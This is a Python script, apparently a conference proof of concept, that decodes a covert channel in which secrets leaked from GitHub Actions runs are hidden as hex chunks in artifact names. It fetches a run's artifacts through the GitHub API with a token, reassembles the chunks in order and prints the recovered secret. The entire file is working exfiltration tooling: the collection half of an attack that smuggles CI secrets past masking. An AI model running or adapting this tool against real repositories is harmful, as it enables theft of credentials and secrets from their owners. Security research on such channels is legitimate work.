#!/usr/bin/env python3
"""
Decoder for Artifact Covert Channel.
Recovers secrets hidden in GitHub Artifact names.

Format: cc1_<RUN_ID>_<IDX>_<CHUNK>

Requirements:
- Authentication via GITHUB_TOKEN or GH_TOKEN.
- Fetches artifact list for a run.
- Parses names, sorts by IDX, decodes Hex.
- Supports --dry-run.
"""

import argparse
import sys
import os
import urllib.request
import urllib.error
import json
import re

def get_artifacts(repo, run_id, token):
    """Fetches list of artifacts for a run using GitHub API."""
    url = f"https://api.github.com/repos/{repo}/actions/runs/{run_id}/artifacts?per_page=100"
    headers = {
        "Authorization": f"Bearer {token}",
        "Accept": "application/vnd.github.v3+json",
        "User-Agent": "DefCon-PoC-Decoder"
    }

    try:
        req = urllib.request.Request(url, headers=headers)
        with urllib.request.urlopen(req) as response:
            data = json.loads(response.read().decode())
            return data.get("artifacts", [])
    except urllib.error.HTTPError as e:
        if e.code == 404:
             print(f"Error: Run {run_id} not found in {repo} (or unauthorized).", file=sys.stderr)
        else:
             print(f"Error fetching artifacts: {e.code} {e.reason}", file=sys.stderr)
        sys.exit(1)
    except Exception as e:
        print(f"Network error: {e}", file=sys.stderr)
        sys.exit(1)

def parse_artifacts(artifacts, run_id_filter):
    """
    Parses artifact names looking for 'cc1_<RUN_ID>_<IDX>_<CHUNK>'.
    Returns a dict {index: hex_chunk}.
    """
    chunks = {}
    # Regex: cc1_<RunID>_<Index>_<HexChunk>
    # Note: RunID is variable, usually digits.
    # We enforce run_id match to avoid noise if we were scanning broadly, 
    # though the API call already scoped to run_id.
    
    # Pattern: cc1_(\d+)_(\d+)_([a-fA-F0-9]+)
    pattern = re.compile(r"^cc1_(\d+)_(\d+)_([a-fA-F0-9]+)$")
    
    for art in artifacts:
        name = art["name"]
        match = pattern.match(name)
        if match:
            found_run_id = match.group(1)
            idx = int(match.group(2))
            chunk = match.group(3)
            
            # Verify Run ID matches (sanity check)
            if str(found_run_id) != str(run_id_filter):
                continue
                
            chunks[idx] = chunk
            
    return chunks

def main():
    parser = argparse.ArgumentParser(description="Decode secret from Artifact Channel.")
    parser.add_argument("--repo", required=True, help="Repository owner/name (e.g. user/repo)")
    
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("--run-id", help="Workflow Run ID to target")
    group.add_argument("--run-url", help="URL of the workflow run")

    parser.add_argument("--token", help="GitHub Personal Access Token. Defaults to GITHUB_TOKEN/GH_TOKEN env.")
    parser.add_argument("--dry-run", action="store_true", help="Print metadata only, do not decode secret.")

    args = parser.parse_args()

    # 1. Resolve Token
    token = args.token or os.environ.get("GITHUB_TOKEN") or os.environ.get("GH_TOKEN")
    if not token:
        print("Error: Authentication required. Set GITHUB_TOKEN env var or use --token.", file=sys.stderr)
        sys.exit(1)

    # 2. Resolve Run ID
    run_id = args.run_id
    if args.run_url:
        # Extract ID from URL like https://github.com/user/repo/actions/runs/123456
        match = re.search(r"actions/runs/(\d+)", args.run_url)
        if match:
            run_id = match.group(1)
        else:
            print("Error: Could not parse Run ID from URL.", file=sys.stderr)
            sys.exit(1)

    # 3. Fetch Artifacts
    print(f"[*] Fetching artifacts for Run {run_id} in {args.repo}...", file=sys.stderr)
    artifacts = get_artifacts(args.repo, run_id, token)
    
    # 4. Parse
    chunks = parse_artifacts(artifacts, run_id)
    
    count = len(chunks)
    print(f"[*] Found {count} matching chunks.", file=sys.stderr)
    
    if count == 0:
        print("Error: No 'cc1' formatted artifacts found.", file=sys.stderr)
        sys.exit(1)

    # 5. Output
    if args.dry_run:
        print(f"[Dry Run] Identified indices: {sorted(chunks.keys())}")
        sys.exit(0)

    # 6. Reconstruct
    sorted_indices = sorted(chunks.keys())
    
    # Check for gaps?
    # Not strictly required, but good for debug
    
    full_hex = "".join([chunks[i] for i in sorted_indices])
    
    try:
        secret = bytes.fromhex(full_hex).decode('utf-8')
        print(secret)
    except ValueError:
        print("Error: Failed to decode hex. Data corrupted?", file=sys.stderr)
        print(f"Raw Hex: {full_hex}", file=sys.stderr)
        sys.exit(1)
    except UnicodeDecodeError:
         print("Error: Decoded bytes are not valid UTF-8.", file=sys.stderr)
         sys.exit(1)

if __name__ == "__main__":
    main()
